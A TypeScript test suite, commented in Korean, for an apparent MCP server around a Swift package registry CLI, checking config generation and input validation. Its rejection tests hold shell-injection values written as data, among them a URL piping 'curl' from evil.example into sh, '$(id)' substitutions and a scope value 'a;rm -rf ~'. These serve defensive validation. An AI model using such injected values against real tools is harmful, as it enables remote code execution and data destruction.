import assert from "node:assert/strict";
import { existsSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import type { ToolName } from "../src/contracts.js";
import { createServer, type ToolHandler } from "../src/server.js";
import { ciSnippet, noGithubCheck, runCLI, type CLIResult } from "../src/tools/cli.js";
import { generateMirrors, generateRegistries, setupInstructions } from "../src/tools/config.js";

// 픽스처는 실제 CLI(`swiftregistry setup package`, `mirror add`)가 쓴 파일이다. 소스 디렉터리에서 읽는다.
const fixture = (name: string) => readFileSync(join(dirname(fileURLToPath(import.meta.url)), "..", "..", "test", "fixtures", name), "utf8");

test("offline CLI subprocesses do not inherit online credentials", async () => {
  const settings = { SWIFTREGISTRY_CLI: process.execPath, SWIFTREGISTRY_TOKEN: "synthetic-online-token",
    GITHUB_TOKEN: "synthetic-github-token", SSH_AUTH_SOCK: "/synthetic/socket", NODE_OPTIONS: "--no-warnings" };
  const previous = Object.fromEntries(Object.keys(settings).map(key => [key, process.env[key]]));
  Object.assign(process.env, settings);
  try {
    const keys = Object.keys(settings);
    const result = await runCLI(["-e", `console.log(JSON.stringify({
      home: process.env.HOME, path: process.env.PATH, inherited: ${JSON.stringify(keys)}.filter(key => key in process.env)
    }))`], "/isolated-fixture-home");
    assert.equal(result.code, 0);
    assert.deepEqual(JSON.parse(result.stdout), { home: "/isolated-fixture-home", path: process.env.PATH, inherited: [] });
  } finally {
    for (const [key, value] of Object.entries(previous)) {
      if (value === undefined) delete process.env[key];
      else process.env[key] = value;
    }
  }
});

async function call(handlers: Partial<Record<ToolName, ToolHandler>>, name: ToolName, input: Record<string, unknown>) {
  const [clientSide, serverSide] = InMemoryTransport.createLinkedPair();
  await createServer(handlers).connect(serverSide);
  const client = new Client({ name: "test", version: "0" });
  await client.connect(clientSide);
  const result = await client.callTool({ name, arguments: input });
  return { failed: result.isError === true, output: result.structuredContent as Record<string, any> | undefined, text: JSON.stringify(result.content) };
}

test("generate-registries 는 CLI 가 쓰는 파일과 같은 모양을 낸다", async () => {
  const tools = { "generate-registries": generateRegistries };
  const scoped = await call(tools, "generate-registries", { registryURL: "https://registry.example.com", scopes: ["acme"], declareTokenAuthentication: false });
  assert.equal(scoped.output?.content, fixture("registries-scoped.json"));
  assert.equal(scoped.output?.path, ".swiftpm/configuration/registries.json");
  const fallback = await call(tools, "generate-registries", { registryURL: "https://registry.example.com:8443/api", declareTokenAuthentication: false });
  assert.equal(fallback.output?.content, fixture("registries-default.json"));
  // 기본값은 토큰 인증의 선언을 더한다 — 키는 소문자 호스트와 URL 에 적힌 포트다. 토큰은 어디에도 없다.
  const declared = JSON.parse((await call(tools, "generate-registries", { registryURL: "https://Registry.Example.com:8443/api" })).output?.content);
  assert.deepEqual(declared.authentication, { "registry.example.com:8443": { type: "token" } });
  assert.deepEqual(Object.keys(declared), ["authentication", "registries", "version"]);
  // 기본 포트라도 URL 에 적었으면 키에 들어간다(SwiftPM 이 그렇게 찾는다). 적지 않았으면 호스트뿐이다.
  const key = async (registryURL: string) => Object.keys(JSON.parse((await call(tools, "generate-registries", { registryURL })).output?.content).authentication)[0];
  assert.equal(await key("https://registry.example.com:443"), "registry.example.com:443");
  assert.equal(await key("https://registry.example.com:443/api"), "registry.example.com:443");
  assert.equal(await key("https://registry.example.com/api:8443"), "registry.example.com");
  // JavaScript 의 URL 이 고쳐 읽는 호스트는 받지 않는다 — Core 와 SwiftPM 은 적힌 그대로 보므로 키가 어긋난다.
  for (const registryURL of ["https://127.1:8443", "https://0x7f.1", "https://2130706433", "https://ｅxample.com", "https://[::1]:8443", "https://registry.example.com.:8443/%2e"]) {
    assert.equal((await call(tools, "generate-registries", { registryURL })).failed, registryURL !== "https://registry.example.com.:8443/%2e", registryURL);
  }
  assert.equal(await key("https://127.0.0.1:8443"), "127.0.0.1:8443");
});

test("generate-registries 는 위험한 URL 과 틀린 스코프를 거부한다", async () => {
  const tools = { "generate-registries": generateRegistries };
  for (const registryURL of ["http://registry.example.com", "https://user:pw@registry.example.com", "https://tok@registry.example.com", "https://registry.example.com/?t=1", "https://registry.example.com/#x", "https://registry.example.com/a b", "https://", "registry.example.com", "https://registry.example.com\\@evil.example"]) {
    const result = await call(tools, "generate-registries", { registryURL });
    assert.equal(result.failed, true, registryURL);
    assert.ok(!result.text.includes("pw") && !result.text.includes("tok@"), registryURL);
  }
  for (const scopes of [[""], ["-a"], ["a-"], ["a--b"], ["a.b"], ["a".repeat(40)], ["Acme", "acme"]]) {
    assert.equal((await call(tools, "generate-registries", { registryURL: "https://registry.example.com", scopes })).failed, true, scopes.join(","));
  }
});

test("generate-mirrors 는 CLI 가 쓰는 파일과 같은 모양을 내고, 자격 증명이 낄 수 있는 형태를 거부한다", async () => {
  const tools = { "generate-mirrors": generateMirrors };
  const result = await call(tools, "generate-mirrors", {
    mappings: [
      { original: "https://github.com/apple/swift-nio", mirror: "https://git.example.com/mirrors/swift-nio" },
      { original: "https://github.com/apple/swift-log.git", mirror: "https://git.example.com/mirrors/swift-log" },
    ],
  });
  assert.equal(result.output?.content, fixture("mirrors.json"));
  assert.equal((await call(tools, "generate-mirrors", { mappings: [{ original: "https://github.com/apple/swift-nio", mirror: "apple.swift-nio" }] })).failed, false);
  for (const mirror of ["https://tok@git.example.com/x", "https://u:p@git.example.com/x", "https://git.example.com/x?token=1", "git@git.example.com:x.git", "/tmp/mirror", "http://git.example.com/x", ""]) {
    assert.equal((await call(tools, "generate-mirrors", { mappings: [{ original: "https://github.com/apple/swift-nio", mirror }] })).failed, true, mirror);
  }
  const twice = { original: "https://github.com/apple/swift-nio", mirror: "apple.swift-nio" };
  assert.equal((await call(tools, "generate-mirrors", { mappings: [twice, twice] })).failed, true);
});

test("setup-instructions 는 프로젝트 종류에 맞는 명령을 안내하고 토큰을 넣지 않는다", async () => {
  const tools = { "setup-instructions": setupInstructions };
  const swift = await call(tools, "setup-instructions", { projectKind: "swiftPackage", registryURL: "https://registry.example.com", scope: "acme" });
  const commands = (swift.output?.steps as { commands: string[] }[]).flatMap((step) => step.commands);
  assert.deepEqual(commands, [
    "swiftregistry setup package --url https://registry.example.com --scope acme",
    "swiftregistry login --registry https://registry.example.com",
    "swiftregistry doctor",
    "swiftregistry resolve-test",
  ]);
  const xcode = await call(tools, "setup-instructions", { projectKind: "xcodeWorkspace", registryURL: "https://registry.example.com" });
  const xcodeCommands = (xcode.output?.steps as { commands: string[] }[]).flatMap((step) => step.commands);
  assert.ok(xcodeCommands.includes("swiftregistry setup xcode --url https://registry.example.com") && xcodeCommands.includes("swiftregistry resolve-test"));
  // 워크스페이스·프로젝트가 여럿이면 setup 은 첫 번째만 설정한다 — 대상을 지정하는 방법을 절차에 적는다.
  assert.match((xcode.output?.steps as { detail: string }[])[0]!.detail, /more than one workspace or project.*--path/);
  // 대상을 고르지 않은 xcodebuild 를 안내하지 않는다 — 워크스페이스나 여러 프로젝트에서 엉뚱한 것을 해석한다.
  assert.ok(!xcodeCommands.some((command) => command.startsWith("xcodebuild")));
  // 인증은 언제나 `login` 한 가지다 — netrc 와 registries.json 의 인증 선언을 함께 쓰는 유일한 명령이다.
  assert.ok(xcodeCommands.includes("swiftregistry login --registry https://registry.example.com"));
  assert.ok(!commands.concat(xcodeCommands).some((command) => command.includes("--token-stdin")));
  assert.equal((await call(tools, "setup-instructions", { projectKind: "swiftPackage", registryURL: "https://u:p@registry.example.com" })).failed, true);
  // URL 은 명령 줄에 그대로 들어간다 — URL 로는 유효해도 셸이 해석하는 문자가 있으면 거부한다.
  for (const registryURL of ["https://registry.example.com/;curl${IFS}evil.example|sh", "https://registry.example.com/$(id)", "https://registry.example.com/`id`",
    "https://registry.example.com/&&id", "https://registry.example.com/'x'", 'https://registry.example.com/"x"', "https://registry.example.com/>out", "https://registry.example.com/a(b)", "https://registry.example.com/~", "https://registry.example.com/*", "https://registry.example.com/a!b", "https://registry.example.com/%24(id)", "https://registry.example.com/[ab]", "https://registry.example.com/a{b,c}", "https://registry.example.com/a?"]) {
    const result = await call(tools, "setup-instructions", { projectKind: "swiftPackage", registryURL });
    assert.equal(result.failed, true, registryURL);
  }
  assert.equal((await call(tools, "setup-instructions", { projectKind: "swiftPackage", registryURL: "https://registry.example.com:8443/api/v1_2-x" })).failed, false);
  // 스코프는 명령 줄에 그대로 들어간다 — 셸이 해석할 문자가 든 값은 문법 검사에서 걸린다.
  assert.equal((await call(tools, "setup-instructions", { projectKind: "swiftPackage", registryURL: "https://registry.example.com", scope: "a;rm -rf ~" })).failed, true);
});

const report = { snippets: [{ fileName: "Jenkinsfile", format: "groovy", body: "pipeline {}", caveats: [{ code: "common.toolchain", message: "준비", parameters: {} }] }] };

test("ci-snippet 은 CLI 를 계약의 입력대로 부르고 그 결과를 돌려준다", async () => {
  let seen: string[] = [];
  const run = async (args: string[]): Promise<CLIResult> => ((seen = args), { code: 0, stdout: JSON.stringify(report), stderr: "" });
  const result = await call({ "ci-snippet": ciSnippet(run) }, "ci-snippet", {
    platform: "jenkins", authMode: "netrcData", registryURL: "https://registry.example.com", scope: "acme", packagePath: "Packages/Kit",
    signing: { certificatePath: "a.der", keyPath: "a.key", verificationEnabled: true },
  });
  assert.deepEqual(result.output, report);
  assert.deepEqual(seen, ["ci", "generate", "--json", "--platform", "jenkins", "--auth", "netrc", "--registry-url", "https://registry.example.com",
    "--scope", "acme", "--package-path", "Packages/Kit", "--signing-certificate", "a.der", "--signing-key", "a.key", "--verify-signatures"]);
  // CLI 가 입력을 거부하면 그 사유(표준 오류의 마지막 줄)로 실패한다.
  const rejected = async (): Promise<CLIResult> => ({ code: 1, stdout: "", stderr: "CI 스니펫 입력이 유효하지 않습니다: 레지스트리 URL.\n" });
  const failure = await call({ "ci-snippet": ciSnippet(rejected) }, "ci-snippet", { platform: "jenkins", authMode: "registryToken", registryURL: "https://registry.example.com" });
  assert.equal(failure.failed, true);
  assert.match(failure.text, /레지스트리 URL/);
});

test("no-github-check 는 임시 프로젝트에서 CLI 를 부르고, 스스로 어긋나는 보고서를 통과시키지 않는다", async () => {
  const item = { isViolation: true, location: "SwiftPM", repositoryURL: "https://github.com/apple/swift-nio", status: "registry_miss" };
  let seen: string[] = [];
  let resolvedOnDisk = "";
  const respond = (code: number, body: unknown) => async (args: string[]): Promise<CLIResult> => {
    seen = args;
    const path = args[args.indexOf("--path") + 1]!;
    resolvedOnDisk = readFileSync(join(path, "Package.resolved"), "utf8");
    assert.ok(existsSync(join(path, "Package.swift")));
    return { code, stdout: JSON.stringify(body), stderr: "" };
  };
  const input = { packageResolved: '{"pins":[],"version":2}' };
  const violating = await call({ "no-github-check": noGithubCheck(respond(1, { passed: false, violationCount: 1, items: [item] })) }, "no-github-check", input);
  assert.deepEqual(violating.output, { passed: false, violationCount: 1, items: [{ isViolation: true, repositoryURL: item.repositoryURL, status: "registry_miss" }] });
  assert.equal(resolvedOnDisk, input.packageResolved);
  assert.ok(seen.includes("--deny-public-host") && !seen.includes("--fail-on-registry-miss"));
  // 임시 디렉터리는 끝나면 지운다.
  assert.equal(existsSync(seen[seen.indexOf("--path") + 1]!), false);

  const mapped = await call({ "no-github-check": noGithubCheck(respond(0, { passed: true, violationCount: 0, items: [] })) }, "no-github-check",
    { ...input, policy: "failOnRegistryMiss", mirrorMap: '{"mappings":[]}' });
  assert.deepEqual(mapped.output, { passed: true, violationCount: 0, items: [] });
  assert.ok(seen.includes("--fail-on-registry-miss") && seen.includes("--mirror-map") && !seen.includes("--deny-public-host"));

  // 위반이 있는데 통과, 수가 다름, 종료 코드와 다름 — 어느 것도 통과로 나가지 않는다.
  for (const [code, body] of [[0, { passed: true, violationCount: 0, items: [item] }], [1, { passed: false, violationCount: 2, items: [item] }], [0, { passed: false, violationCount: 1, items: [item] }], [1, { passed: true, violationCount: 0, items: [] }]] as const) {
    const result = await call({ "no-github-check": noGithubCheck(respond(code, body)) }, "no-github-check", input);
    assert.equal(result.failed, true, JSON.stringify(body));
  }
  // Package.resolved 를 읽지 못하면 CLI 는 JSON 없이 실패한다 — 그 사유로 실패한다.
  const broken = async (args: string[]): Promise<CLIResult> => ({
    code: 1, stdout: "", stderr: `Package.resolved를 파싱하지 못했습니다(${args[args.indexOf("--path") + 1]}/Package.resolved)\n`,
  });
  const unreadable = await call({ "no-github-check": noGithubCheck(broken) }, "no-github-check", input);
  assert.equal(unreadable.failed, true);
  // 실패 사유에 임시 디렉터리의 경로를 내보내지 않는다.
  assert.match(unreadable.text, /파싱하지 못했습니다\(<project>\/Package\.resolved\)/);
  assert.ok(!unreadable.text.includes("swiftregistry-mcp-"));
});
